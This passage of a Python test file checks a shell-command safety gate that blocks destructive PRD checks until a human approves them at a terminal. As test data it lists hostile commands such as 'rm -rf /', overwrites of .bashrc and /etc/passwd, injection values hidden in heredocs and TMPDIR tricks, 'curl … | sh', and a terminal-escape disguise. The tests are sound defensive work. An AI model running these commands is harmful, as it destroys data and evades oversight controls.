        files = [p for p in prd.numbered_files(Path(ROOT) / "product/prd")
                 if prd.file_number(p) >= 25]
        self.assertGreaterEqual(len(files), 20)
        for path in files:
            self.assertEqual(prd.blocked_checks(path, ROOT), [], path.name)


class MarkerAndEnv(SafetyCase):
    """PRD-050: the gate's temp markers cannot be forged; `env -` is `env -i`."""

    def test_literal_mktemp_marker_is_not_temp(self):
        self.assertBlocked("rm -rf '/etc/x/<mktemp>'", "rm -rf /etc/x/'<mktemp>'",
                           "rm -rf '<mktemp>'",
                           "echo x > '/etc/<mktemp>'",
                           "cd '/etc/<mktemp>' && rm -rf x")

    def test_literal_tmpdir_marker_is_not_temp(self):
        self.assertBlocked("rm -rf '/etc/<tmpdir>/'", "rm -rf /srv/u/'<tmpdir>'/x",
                           "echo x > '/etc/<tmpdir>'", "rm -rf ../'<tmpdir>'")

    def test_marker_text_inside_the_repo_is_an_ordinary_path(self):
        self.assertAllowed("sed -i 's/<tmpdir>/X/' docs/x.md", "touch 'docs/<mktemp>.md'",
                           "mkdir -p 'a/<tmpdir>'", "echo x > 'notes <tmpdir>.txt'",
                           "rm -rf sub/'<mktemp>'")

    def test_forged_marker_through_a_variable_is_not_temp(self):
        self.assertBlocked("m='/etc/x/<mktemp>'; rm -rf $m",
                           "d=$(mktemp -d -p '/etc/<mktemp>') && rm -rf $d",
                           "TMPDIR='/etc/<tmpdir>'; rm -rf $TMPDIR/x")

    def test_real_mktemp_and_tmpdir_still_allowed(self):
        self.assertAllowed("d=$(mktemp -d) && echo hi > $d/x && rm -rf $d",
                           'd=$(mktemp -d -t pa) && rm -rf "$d"',
                           "echo x > $TMPDIR/pa-x && rm -f $TMPDIR/pa-x",
                           "d=$(mktemp -d) && cd $d && echo ok > f",
                           "cd $TMPDIR && rm -rf pa-x",
                           "grep -c '<mktemp>' tools/pa/prd.py")
        self.assertBlocked("cd $TMPDIR && rm -rf ../x",
                           "d=$(mktemp -d) && cd $d && rm -rf ../x")

    def test_nul_in_check_is_blocked(self):
        for cmd in ("rm -rf /etc/x/\0mktemp", "echo 'a\0b'", "echo $(echo \0)"):
            self.assertIn("unreadable character", " ".join(blocked(cmd)), repr(cmd))

    def test_env_dash_is_ignore_environment(self):
        self.assertBlocked("env - rm -rf /", "env - sudo true", "env - FOO=1 rm -rf /",
                           "env - -- rm -rf /", "env -i - rm -rf /",
                           "env - sh -c 'rm -rf /'", "nohup env - rm -rf /",
                           "timeout 5 env - rm -rf /", "env - - rm -rf /")

    def test_env_dash_after_double_dash(self):
        self.assertBlocked("env -- - rm -rf /", "env -- - sudo true", "env -i -- - rm -rf /",
                           "env -- - sh -c 'rm -rf /'", "env -- - git push origin main")
        self.assertAllowed("env -- - true", "env -- -")
        self.assertAllowed("env - python3 -c 'print(1)'", "env - FOO=1 true", "env -")

    def test_checks_of_prd_025_plus_still_not_blocked(self):
        files = [p for p in prd.numbered_files(Path(ROOT) / "product/prd")
                 if prd.file_number(p) >= 25]
        self.assertGreaterEqual(len(files), 20)
        for path in files:
            self.assertEqual(prd.blocked_checks(path, ROOT), [], path.name)


class TmpdirAndDotdot(SafetyCase):
    """PRD-053: $TMPDIR is a temp dir only while nothing can have changed it; `..` above
    a mktemp dir or $TMPDIR is unknown."""

    def test_tmpdir_reassigned_through_any_env_spelling(self):
        self.assertBlocked("env -i TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "env - TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "env -- TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "/usr/bin/env TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "nohup env TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "timeout 5 env TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "command env TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "env 'TMPDIR=/etc' sh -c 'rm -rf $TMPDIR/x'",
                           "env -i TMPDIR=/etc bash -c 'echo x > $TMPDIR/passwd'",
                           "env -u TMPDIR sh -c 'rm -rf $TMPDIR/x'")

    def test_tmpdir_in_clean_env_is_untrusted(self):
        self.assertBlocked("env -i sh -c 'rm -rf $TMPDIR/x'", "env - sh -c 'rm -rf $TMPDIR/x'",
                           "env -i bash -c 'echo x > $TMPDIR/x'",
                           "env -i sh -c \"sh -c 'rm -rf \\$TMPDIR/x'\"")
        self.assertAllowed("sh -c 'rm -rf $TMPDIR/pa-x'")

    def test_tmpdir_parameter_expansion_is_untrusted(self):
        self.assertBlocked("rm -rf ${TMPDIR:-/etc}/x", "rm -rf ${TMPDIR-/etc}/x",
                           "rm -rf ${TMPDIR:=/etc}/x", "rm -rf ${TMPDIR:+/etc}/x",
                           "echo x > ${TMPDIR:-/etc}/x", "rm -rf ${TMPDIR:-/tmp/../etc}/x",
                           "rm -rf ${TMPDIR:-tmp}/x", "rm -rf ${TMPDIR:-/tmp}/../x",
                           "env -i sh -c 'rm -rf ${TMPDIR:-/tmp}/x'")
        # a default that is itself a temp dir: either way the path is temp (PRD-045 idiom)
        self.assertAllowed("rm -rf ${TMPDIR}/pa-x", "rm -rf ${TMPDIR:-/tmp}/pa-x")

    def test_run_check_sets_tmpdir(self):
        env = {k: v for k, v in os.environ.items() if k != "TMPDIR"}
        with mock.patch.dict(os.environ, env, clear=True):
            ok, out = prd.run_check('printf %s "$TMPDIR"', str(self.tmp))
        self.assertTrue(ok, out)
        self.assertEqual(out, tempfile.gettempdir())
        with mock.patch.dict(os.environ, {"TMPDIR": ""}):
            ok, out = prd.run_check('printf %s "$TMPDIR"', str(self.tmp))
        self.assertTrue(out, "TMPDIR is empty at run time")
        with mock.patch.dict(os.environ, {"TMPDIR": str(self.tmp)}):
            ok, out = prd.run_check('printf %s "$TMPDIR"', str(self.tmp))
        self.assertEqual(out, str(self.tmp))

    def test_dotdot_above_temp_dir_is_blocked(self):
        self.assertBlocked("d=$(mktemp -d) && rm -rf $d/../../x",
                           'd=$(mktemp -d) && rm -rf "$d"/../../etc',
                           "d=$(mktemp -d) && rm -rf $d/..",
                           "rm -rf $TMPDIR/../x", "rm -rf $TMPDIR/..",
                           "echo x > $TMPDIR/../x",
                           "d=$(mktemp -d) && cd $d/../.. && rm -rf x",
                           "cd $TMPDIR/.. && rm -rf x",
                           "d=$(mktemp -d); e=$d/../../x; rm -rf $e",
                           "d=$(mktemp -d) && rm -rf $d/a/../../x")

    def test_dotdot_inside_made_dir_allowed(self):
        self.assertAllowed("d=$(mktemp -d) && mkdir -p $d/a && rm -rf $d/a/../b",
                           "d=$(mktemp -d) && rm -rf $d",
                           "echo x > $TMPDIR/pa-x && rm -f $TMPDIR/pa-x",
                           "echo x > $TMPDIR/a/../pa-x",
                           "d=$(mktemp -d) && cd $d/a/.. && rm -rf x")

    def test_tmpdir_assigned_in_nested_text_is_untrusted(self):
        self.assertBlocked("sh -c 'true; TMPDIR=/etc; rm -rf $TMPDIR/x'",
                           "bash -c 'export TMPDIR=/etc; rm -rf \"$TMPDIR\"/x'",
                           "sh -c 'unset TMPDIR; rm -rf $TMPDIR/x'",
                           "bash -c 'true; TMPDIR=; rm -rf ${TMPDIR-/tmp}/x'",
                           "bash <<'E'\nTMPDIR=/etc\nrm -rf $TMPDIR/x\nE",
                           "bash <<< 'true; TMPDIR=/etc; rm -rf $TMPDIR/x'",
                           "x=$(TMPDIR=/etc; rm -rf $TMPDIR/x)",
                           "cat <(true; TMPDIR=/etc; rm -rf $TMPDIR/x)",
                           "trap 'true; TMPDIR=/etc; rm -rf $TMPDIR/x' EXIT",
                           "sh -c 'true; for TMPDIR in /etc; do rm -rf $TMPDIR/x; done'",
                           "sh -c 'TMPDIR=/etc'; d=$(mktemp -d); rm -rf $TMPDIR/x",
                           "eval 'TMPDIR=/etc'; rm -rf $TMPDIR/x")

    def test_tmpdir_set_by_builtin_behind_wrapper_or_keyword(self):
        self.assertBlocked("command unset TMPDIR; rm -rf $TMPDIR/x",
                           "builtin unset TMPDIR; rm -rf $TMPDIR/x",
                           "time unset TMPDIR; rm -rf $TMPDIR/x",
                           "command read TMPDIR < f; rm -rf $TMPDIR/x",
                           "command printf -v TMPDIR /etc; rm -rf $TMPDIR/x",
                           "while read TMPDIR; do rm -rf $TMPDIR/x; done < f",
                           "if read TMPDIR; then rm -rf $TMPDIR/x; fi < f",
                           "{ read TMPDIR; rm -rf $TMPDIR/x; } < f",
                           ": $((TMPDIR=5)); rm -rf $TMPDIR/x",
                           "let TMPDIR=5; rm -rf $TMPDIR/x")

    def test_tmpdir_text_in_arguments_is_not_an_assignment(self):
        self.assertAllowed("grep -q 'TMPDIR=' docs/x.md; rm -f $TMPDIR/pa-x",
                           'echo "TMPDIR=$TMPDIR" && rm -f $TMPDIR/pa-x',
                           "git log --grep TMPDIR=x && rm -f $TMPDIR/pa-x")

    def test_mktemp_suffix_allowed(self):
        self.assertAllowed("f=$(mktemp).json && echo x > $f && rm -f $f",
                           "f=$(mktemp) && echo x > $f.bak && rm -f $f $f.bak",
                           "d=$(mktemp -d) && tar -czf $d.tgz -C $d . && rm -rf $d $d.tgz",
                           "d=$(mktemp -d) && cp -r $d ${d}_copy && rm -rf ${d}_copy",
                           "f=$(mktemp) && mv $f $f.txt && rm -f $f.txt")
        self.assertBlocked("d=$(mktemp -d) && rm -rf $d/..", "d=$(mktemp -d) && rm -rf $d/../x",
                           "d=$(mktemp -d) && rm -rf $d.x/../../y", "rm -rf ${TMPDIR}x")

    def test_checks_of_prd_025_plus_keep_verdicts(self):
        files = [p for p in prd.numbered_files(Path(ROOT) / "product/prd")
                 if prd.file_number(p) >= 25]
        self.assertGreaterEqual(len(files), 20)
        for path in files:
            self.assertEqual(prd.blocked_checks(path, ROOT), [], path.name)


class ExpansionSetters(SafetyCase):
    """PRD-054: a declare-family setter with an expansion in TMPDIR's value, at any depth
    and behind keywords, wrappers or options; `uv run env TMPDIR=`; `unset` of a name built
    from an expansion; an escaped dollar in an unquoted heredoc fed to a shell."""

    def test_declare_family_setter_with_expansion_in_nested_text(self):
        self.assertBlocked("bash -c 'export TMPDIR=\"$WORKDIR\"; rm -rf $TMPDIR/x'",
                           "bash -c 'export TMPDIR=\"$HOME/tmp\"; rm -rf \"$TMPDIR\"/x'",
                           "sh -c 'export TMPDIR=\"$1\"; rm -rf \"$TMPDIR\"/x' sh /etc",
                           "bash -c 'declare -x TMPDIR=\"$HOME\"; rm -rf $TMPDIR/x'",
                           "bash -c 'readonly TMPDIR=$HOME; rm -rf $TMPDIR/x'",
                           "bash -c 'typeset TMPDIR=$HOME; rm -rf $TMPDIR/x'",
                           "bash -c 'f() { local TMPDIR=$1; rm -rf $TMPDIR/x; }; f /etc'",
                           "x=$(export TMPDIR=$HOME; rm -rf $TMPDIR/x)",
                           "trap 'export TMPDIR=$HOME; rm -rf $TMPDIR/x' EXIT",
                           "bash <<< 'export TMPDIR=$HOME; rm -rf $TMPDIR/x'",
                           "bash <<'E'\nexport TMPDIR=\"$HOME/.cache/tmp\"\nrm -rf \"$TMPDIR\"/build\nE")

    def test_declare_family_setter_with_expansion_behind_keyword_or_wrapper(self):
        self.assertBlocked(
            "if [ -z \"$CI\" ]; then export TMPDIR=\"$WORKDIR\"; fi; rm -rf $TMPDIR/x",
            "{ export TMPDIR=\"$WORKDIR\"; rm -rf $TMPDIR/x; }",
            "for i in 1; do export TMPDIR=\"$x\"; done; rm -rf $TMPDIR/x",
            "f() { export TMPDIR=\"$1\"; }; f /etc; rm -rf $TMPDIR/x",
            "! export TMPDIR=$x; rm -rf $TMPDIR/x",
            "declare -x TMPDIR=\"$x\"; rm -rf $TMPDIR/x",
            "export \"TMPDIR=$x\"; rm -rf $TMPDIR/x",
            "command export TMPDIR=\"$x\"; rm -rf $TMPDIR/x",
            "time export TMPDIR=$x; rm -rf $TMPDIR/x",
            "eval 'declare -x TMPDIR=\"$WORKDIR\"; rm -rf $TMPDIR/x'")
        # a setter behind a wrapper never makes its name trusted
        self.assertBlocked("nohup export d=$TMPDIR/pa; rm -rf $d/x",
                           "X=$TMPDIR/a; if :; then export X=/etc; fi; rm -rf $X")

    def test_uv_run_env_tmpdir_is_counted(self):
        self.assertBlocked("uv run env TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'",
                           "uv run --no-sync env TMPDIR=/etc sh -c 'rm -rf $TMPDIR/x'")

    def test_unset_name_from_expansion(self):
        self.assertBlocked("for v in TMPDIR TMP TEMP; do unset $v; done; rm -rf $TMPDIR/x",
                           "for v in TMPDIR TMP TEMP; do unset \"$v\"; done; rm -rf $TMPDIR/x",
                           "v=TMPDIR; unset $v; rm -rf $TMPDIR/x",
                           "unset ${!TMP*}; rm -rf $TMPDIR/x")
        self.assertIn("a name built from an expansion", " ".join(blocked("unset $v")))

    def test_brace_list_in_setter_name_word(self):
        self.assertBlocked("export {TMPDIR,TMP,TEMP}=/etc; rm -rf $TMPDIR/x",
                           "export {TMPDIR,TMP,TEMP}=\"$WORK\"; rm -rf $TMPDIR/x",
                           "bash -c 'export {TMPDIR,TMP}=/etc; rm -rf $TMPDIR/x'",
                           "declare -x {TMPDIR,TMP}=$x; rm -rf $TMPDIR/x",
                           "unset {TMPDIR,TMP}; rm -rf $TMPDIR/x",
                           "d=$(mktemp -d); export {d,e}=/etc; rm -rf $d",
                           "export {GIT_SSH,X}=evil",
                           "export {A,$x}=1")
        self.assertAllowed("export {http,https}_proxy=http://x; echo x > $TMPDIR/pa-x")

    def test_escaped_dollar_in_unquoted_heredoc_to_shell(self):
        self.assertBlocked("bash <<E\nrm -rf \\$HOME/x\nE",
                           "sh <<E\nrm -rf \"\\$HOME\"/x\nE",
                           "bash <<E\necho x > \\$HOME/.bashrc\nE",
                           "bash <<E\nexport TMPDIR=/etc\nrm -rf \\$TMPDIR/x\nE",
                           "bash <<E\nrm -rf \\`echo /etc\\`/x\nE",
                           "bash <<E\nrm -rf '$HOME'/x\nE",
                           "bash <<E\nrm -rf \\\\$HOME/x\nE",
                           "bash -s <<E\nrm -rf \\$HOME/x\nE",
                           "env bash <<E\nrm -rf \\$HOME/x\nE",
                           "bash <<-E\n\trm -rf \\$HOME/x\n\tE",
                           "d=$TMPDIR/pa; bash <<E\nrm -rf \\$d/x\nE")
        self.assertAllowed("cat <<E > $TMPDIR/pa-x\nprice \\$5\nE",
                           "bash <<E\necho \\$HOME\nE",
                           "bash <<'E'\necho \\$HOME\nE")

    def test_outer_expansion_read_literally_by_inner_shell(self):
        self.assertBlocked("bash <<EOF\n# it's a cleanup step\nrm -rf '$BUILD_DIR'/out\nEOF",
                           "bash <<E\n# don't remove the cache\nrm -rf '$HOME'/x\nE",
                           "bash <<E\n# say \"hi\nrm -rf '$HOME'/x\nE",
                           "bash <<E\ncat <<'F'\nit's\nF\nrm -rf '$HOME'/x\nE",
                           "bash <<E\necho x # '\nrm -rf '$HOME'/x\nE",
                           "bash <<E\n# don't\ncd '$HOME' && rm -rf x\nE",
                           "bash <<E\n# cleanup $HOME\nE")
        self.assertAllowed("bash <<E\necho 'a b' > $TMPDIR/pa-x\nE",
                           "bash <<E\n# don't\necho x > $TMPDIR/pa-x\nE",
                           "bash <<E\necho \"$HOME\" > $TMPDIR/pa-x\nE")

    def test_escaped_heredoc_reads_like_the_matching_c_text(self):
        # loosened: an escaped $(mktemp -d) or $((...)) is the inner shell's, as in -c text
        self.assertAllowed("bash <<E\nrm -rf \\$(mktemp -d)/x\nE",
                           "bash <<E\necho \\$((1+2)) > $TMPDIR/pa-x\nE")
        # tightened: a name assigned in the body and used escaped is not trusted, as in -c
        self.assertBlocked("bash <<E\nd=\\$(mktemp -d); rm -rf \\$d\nE",
                           "bash -c 'd=$(mktemp -d); rm -rf $d'")

    def test_harmless_tmpdir_mentions_stay_allowed(self):
        self.assertAllowed("export PA_TMP=$TMPDIR/pa; mkdir -p $PA_TMP && rm -rf $PA_TMP",
                           "export FOO=1; echo x > $TMPDIR/pa-x",
                           "echo \"TMPDIR=$TMPDIR\" && rm -f $TMPDIR/pa-x",
                           "cat > $TMPDIR/pa-x <<'E'\nTMPDIR=/etc\nexport TMPDIR=/q\nE",
                           "d=$(mktemp -d) && rm -rf $d",
                           "export PA_X=\"$TMPDIR/pa\"; rm -rf \"$PA_X\"")


class GateFollowups(SafetyCase):
    """PRD-055: the last gate follow-ups of the PRD-054 review."""

    def test_assignment_behind_keyword_is_counted(self):
        self.assertBlocked(
            "X=$TMPDIR/a; if :; then X=/etc; fi; rm -rf $X",
            "d=$(mktemp -d); if [ -n \"$CI\" ]; then d=$RUNNER_TEMP/x; fi; rm -rf $d",
            "d=$(mktemp -d); if true; then :; else d=/etc; fi; rm -rf $d",
            "d=$(mktemp -d); for i in 1; do d=/etc; done; rm -rf $d",
            "d=$(mktemp -d); while true; do d=/etc; break; done; rm -rf $d",
            "d=$(mktemp -d); { d=/etc; }; rm -rf $d",
            "d=$(mktemp -d); ! d=/etc; rm -rf $d",
            "d=$(mktemp -d); time d=/etc; rm -rf $d",
            "d=$(mktemp -d); if d=/etc; then :; fi; rm -rf $d",
            "d=$(mktemp -d); if true; then for d in /etc /usr; do :; done; fi; rm -rf $d",
            "d=$(mktemp -d); if true; then d=; fi; rm -rf $d/x",
            "d=$(mktemp -d); if true; then d=$HOME; fi; echo x > $d/.bashrc",
            "export d=$(mktemp -d); if true; then d=/etc; fi; sh -c 'rm -rf $d/x'")

    def test_prefix_name_not_trusted_in_unquoted_heredoc_body(self):
        self.assertBlocked("d=$TMPDIR/pa bash <<E\nrm -rf $d/x\nE",
                           "WORK=$(mktemp -d) bash <<EOF\ncd $WORK\nrm -rf $WORK/build\nEOF",
                           "d=$TMPDIR/pa sh <<E\necho x > $d/passwd\nE",
                           "export d=/etc; d=$TMPDIR/pa bash <<E\nrm -rf $d/x\nE",
                           "d=$TMPDIR/pa bash <<E\nrm -rf ${d}/x\nE")

    def test_expansion_after_lone_backslash_in_heredoc_is_refused(self):
        self.assertBlocked("bash <<E\nrm -rf \\\\\\\n$HOME/x\nE",
                           "bash <<E\ncd \\\\\\\n$HOME && rm -rf x\nE",
                           "sh <<E\nrm -rf \\\\\\\n$HOME/x\nE",
                           "bash <<E\necho x > \\\\\\\n$HOME/.profile\nE",
                           "bash <<E\nmv x \\\\\\\n$HOME/y\nE",
                           "bash -s <<E\necho x > \\\\\\\n$HOME/f\nE",
                           "env bash <<E\necho x > \\\\\\\n$HOME/f\nE",
                           "bash <<E\nrm -rf \\\\$HOME/x\nE")

    def test_followup_allowed_rows_stay_allowed(self):
        self.assertAllowed("d=$(mktemp -d); if [ -d $d ]; then rm -rf $d; fi",
                           "d=$(mktemp -d); if true; then :; fi; rm -rf $d",
                           "d=$TMPDIR/pa bash <<E\nrm -rf \\$d/x\nE",
                           "bash <<E\necho x > \\\\\n$TMPDIR/pa-x\nE",
                           "bash <<E\nmkdir -p \\\\\n  $TMPDIR/pa-x && touch \\\\\n"
                           "  $TMPDIR/pa-x/f\nE",
                           "bash <<E\necho x > \\\n$TMPDIR/pa-x\nE")


class Approvals(SafetyCase):
    def test_hash_is_sha256_of_the_exact_string(self):
        cmd = "sudo true  # x"
        self.assertEqual(prd.cmd_hash(cmd), hashlib.sha256(cmd.encode("utf-8")).hexdigest())
        self.assertNotEqual(prd.cmd_hash(cmd), prd.cmd_hash(cmd + " "))

    def test_approval_round_trip_and_edit_voids_it(self):
        self.assertFalse(prd.is_approved("sudo true", "."))
        prd.record_approval("sudo true", ".", prd="PRD-099")
        self.assertTrue(prd.is_approved("sudo true", "."))
        self.assertFalse(prd.is_approved("sudo true ", "."))
        data = json.loads(self.allow.read_text())
        entry = data["approved"][prd.cmd_hash("sudo true")]
        self.assertEqual((entry["prd"], entry["cmd"]), ("PRD-099", "sudo true"))
        self.assertTrue(entry["at"])

    def test_corrupt_or_missing_file_approves_nothing(self):
        self.assertEqual(prd.load_approved("."), {})
        self.allow.write_text("{not json")
        self.assertEqual(prd.load_approved("."), {})
        self.assertFalse(prd.is_approved("sudo true", "."))
        self.allow.write_text('["x"]')
        self.assertFalse(prd.is_approved("sudo true", "."))

    def test_default_path_is_the_git_common_dir(self):
        with mock.patch.dict(os.environ, {}, clear=False):
            os.environ.pop("PA_APPROVED_CHECKS", None)
            path = prd.approvals_path(ROOT)
            common = subprocess.run(["git", "rev-parse", "--git-common-dir"], cwd=ROOT,
                                    stdout=subprocess.PIPE, universal_newlines=True).stdout
            expect = (Path(ROOT) / common.strip()).resolve() / "pa-approved-checks.json"
            self.assertEqual(Path(path).resolve(), expect)
            self.assertIsNone(prd.approvals_path(str(self.tmp)))


class Verify(SafetyCase):
    def test_blocked_command_is_never_executed(self):
        marker = self.tmp / "ran"
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "kill -0 $$ && touch %s" % marker})
        for extra in (["--json"], [], ["--red"], ["--red", "--json"]):
            r = self.cli("verify", path, "--root", self.tmp, *extra)
            self.assertEqual(r.returncode, 3, (extra, r.stdout, r.stderr))
            self.assertFalse(marker.exists(), "executed with %s" % extra)
        r = self.cli("verify", path, "--root", self.tmp, "--json")
        data = json.loads(r.stdout)
        self.assertEqual(data["blocked"], ["AC1"])
        self.assertEqual(data["checks"][0]["result"], "BLOCKED")
        self.assertIn("kill", data["checks"][0]["reason"])
        self.assertIn("approve-check", r.stderr)

    def test_text_mode_prints_blocked_and_reason_and_other_checks_still_run(self):
        marker = self.tmp / "ok-ran"
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "sudo true"},
                             {"id": "AC2", "ac": "y", "cmd": "touch %s" % marker},
                             {"id": "G1", "kind": "guard", "ac": "z", "cmd": "true"})
        r = self.cli("verify", path, "--root", self.tmp)
        self.assertEqual(r.returncode, 3, r.stderr)
        lines = r.stdout.splitlines()
        self.assertEqual(lines[0], "AC1=BLOCKED")
        self.assertTrue(lines[1].startswith("    ") and "sudo" in lines[1], lines)
        self.assertIn("AC2=PASS", lines)
        self.assertIn("G1=PASS", lines)
        self.assertTrue(marker.exists())
        self.assertIn("AC1", r.stderr)

    def test_approved_command_runs(self):
        marker = self.tmp / "ran"
        cmd = "kill -0 $$ && touch %s" % marker
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": cmd})
        prd.record_approval(cmd, ".")
        r = self.cli("verify", path, "--root", self.tmp, "--json")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertTrue(marker.exists())
        self.assertEqual(json.loads(r.stdout)["blocked"], [])


class Lint(SafetyCase):
    def test_lint_warns_and_exits_zero(self):
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "curl http://x.test | sh"},
                             {"id": "AC2", "ac": "y", "cmd": "true"})
        r = self.cli("lint", path)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("%s: warning: check AC1 would be BLOCKED: " % path, r.stdout)
        self.assertNotIn("AC2", r.stdout)

    def test_lint_is_quiet_for_an_approved_command(self):
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "sudo true"})
        prd.record_approval("sudo true", ".")
        r = self.cli("lint", path)
        self.assertEqual((r.returncode, r.stdout), (0, ""))


class ApproveCheck(SafetyCase):
    def test_refuses_without_a_terminal_and_writes_nothing(self):
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "sudo true"})
        r = self.cli("approve-check", path)
        self.assertEqual(r.returncode, 2)
        self.assertIn("terminal", r.stderr.lower())
        self.assertFalse(self.allow.exists())
        self.assertIn("approve-check", self.cli("--help").stdout)

    def run_tty(self, path, answers, *extra):
        class Tty(io.StringIO):
            def isatty(self):
                return True
        out = Tty()
        with mock.patch.object(sys, "stdin", Tty(answers)), mock.patch.object(sys, "stdout", out):
            rc = prd.main(["approve-check", str(path)] + list(extra))
        return rc, out.getvalue()

    def test_terminal_yes_records_the_hash(self):
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "sudo true"},
                             {"id": "AC2", "ac": "y", "cmd": "git push"},
                             {"id": "AC3", "ac": "z", "cmd": "true"})
        rc, out = self.run_tty(path, "y\nn\n")
        self.assertEqual(rc, 0)
        self.assertIn("sudo true", out)
        self.assertIn("approve? [y/N]", out)
        self.assertNotIn("AC3", out)
        self.assertTrue(prd.is_approved("sudo true", "."))
        self.assertFalse(prd.is_approved("git push", "."))

    def test_command_is_shown_escaped_with_length_and_hash(self):
        cmd = "sudo true\x1b[2K\rls"
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": cmd})
        rc, out = self.run_tty(path, "n\n")
        self.assertEqual(rc, 0)
        self.assertNotIn("\x1b", out)
        self.assertIn("\\x1b[2K\\x0dls", out)
        self.assertIn("%d chars" % len(cmd), out)
        self.assertIn(prd.cmd_hash(cmd)[:12], out)

    def test_id_approves_any_cmd_check_and_root_is_taken(self):
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "true"})
        rc, out = self.run_tty(path, "y\n", "--id", "AC1", "--root", str(self.tmp))
        self.assertEqual(rc, 0)
        self.assertTrue(prd.is_approved("true", "."))

    def test_a_check_cannot_approve_a_later_one(self):
        later = "sudo true"
        entry = json.dumps({"approved": {prd.cmd_hash(later): {"prd": "x"}}})
        path = self.prd_file({"id": "AC1", "ac": "x",
                              "cmd": "echo '%s' > %s" % (entry, self.allow)},
                             {"id": "AC2", "ac": "y", "cmd": later})
        r = self.cli("verify", path, "--root", self.tmp, "--json")
        self.assertEqual(r.returncode, 3)
        self.assertEqual(json.loads(r.stdout)["blocked"], ["AC1", "AC2"])
        self.assertFalse(self.allow.exists())

    def test_id_limits_the_question_to_one_check(self):
        path = self.prd_file({"id": "AC1", "ac": "x", "cmd": "sudo true"},
                             {"id": "AC2", "ac": "y", "cmd": "git push"})
        rc, out = self.run_tty(path, "y\n", "--id", "AC2")
        self.assertEqual(rc, 0)
        self.assertNotIn("sudo true", out)
        self.assertTrue(prd.is_approved("git push", "."))
        self.assertFalse(prd.is_approved("sudo true", "."))


class TrustRule(SafetyCase):
    """PRD-058: a check that may set a variable out of the gate's sight trusts no name."""

    def test_dynamic_setters_drop_trust_in_names(self):
        self.assertBlocked(
            'd=$(mktemp -d); command eval "d=/opt/data"; rm -rf "$d"',
            'd=$(mktemp -d); ! eval d=/opt/data; rm -rf "$d"',
            'd=$(mktemp -d); builtin eval "d=/opt/data"; rm -rf "$d"',
            'd=$(mktemp -d); time eval "d=/opt/data"; rm -rf "$d"',
            'd=$(mktemp -d); eval \'eval d=/opt/data\'; rm -rf "$d"',
            'd=$(mktemp -d); eval "$CMD"; rm -rf "$d"',
            'd=$(mktemp -d); trap "d=/opt/data" DEBUG; rm -rf "$d"',
            'd=$(mktemp -d); command trap "d=/opt/data" DEBUG; rm -rf "$d"',
            'd=$(mktemp -d); trap -- \'d=/opt/data\' DEBUG; rm -rf "$d"',
            'd=$(mktemp -d); trap \'command eval d=/opt/data\' DEBUG; rm -rf "$d"',
            'd=$(mktemp -d); . ./env.sh; rm -rf "$d"',
            'd=$(mktemp -d); source env.sh; rm -rf "$d"',
            'd=$(mktemp -d); if eval "d=/opt/data"; then rm -rf "$d"; fi')

    def test_glued_options_drop_trust_in_names(self):
        self.assertBlocked(
            'd=$(mktemp -d); printf -vd /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); printf \'-vd\' /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); printf -v d /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); read -rad <<< /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); read -ad <<< /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); read -ra d <<< /opt/data; rm -rf "$d"',
            'd=$(mktemp -d); while read -rad; do :; done <<< /opt/data; rm -rf "$d"')

    def test_untrusted_expansion_in_shell_heredoc_is_refused(self):
        self.assertBlocked(
            'x="; rm -rf /opt/data"; bash <<EOF\necho $x\nEOF',
            'x="; rm -rf /opt/data"; bash <<EOF\necho ${x}\nEOF',
            'x="$TMPDIR/a; rm -rf /opt/data"; bash <<EOF\nmkdir -p $x\nEOF',
            'bash <<EOF\necho $CI_CMD\nEOF',
            'bash <<EOF\necho $1\nEOF',
            'bash <<EOF\necho ${x:-; rm -rf /opt/data}\nEOF',
            'bash <<EOF\necho $(cat cmds.txt)\nEOF',
            'bash <<EOF\necho `cat cmds.txt`\nEOF')

    def test_env_assignment_spellings_stay_blocked(self):
        self.assertBlocked(
            'export d=$(mktemp -d); env "d=/opt/data" bash -c \'rm -rf "$d"\'',
            'export d=$(mktemp -d); env d"=/opt/data" bash -c \'rm -rf "$d"\'',
            "export d=$(mktemp -d); env d\\=/opt/data bash -c 'rm -rf $d/x'",
            'export d=$(mktemp -d); env X=1 "d=/opt/data" sh <<\'E\'\nrm -rf $d/x\nE')

    def test_unseen_setters_also_cover_pwd_home_and_eval_dashdash(self):
        """Review follow-ups: the flag also drops $PWD, $HOME and $TMPDIR, a nested shell's
        own assignment counts, and eval -- is read like bash reads it."""
        self.assertBlocked(
            'printf -vPWD /opt/data; rm -rf "$PWD/x"',
            'command eval "PWD=/opt/data"; rm -rf "$PWD/x"',
            'bash -c \'PWD=/opt/data; rm -rf "$PWD/x"\'',
            'command eval \'HOME="; rm -rf /opt/data"\'; bash <<EOF\necho $HOME\nEOF',
            'printf -vHOME "; rm -rf /opt/data"; bash <<EOF\necho $HOME\nEOF',
            'bash -c \'HOME="; rm -rf /opt/data"; bash <<EOF\necho $HOME\nEOF\'',
            'd=$(mktemp -d); eval -- "d=/opt/data"; rm -rf "$d"',
            "eval -- 'rm -rf /opt/data'",
            "eval -x 'echo hi'")
        self.assertAllowed("eval -- 'echo hi'", 'rm -rf "$PWD/x"',
                           'bash -c \'rm -rf "$PWD/x"\'')

    def test_assignment_inside_a_substitution_drops_trust(self):
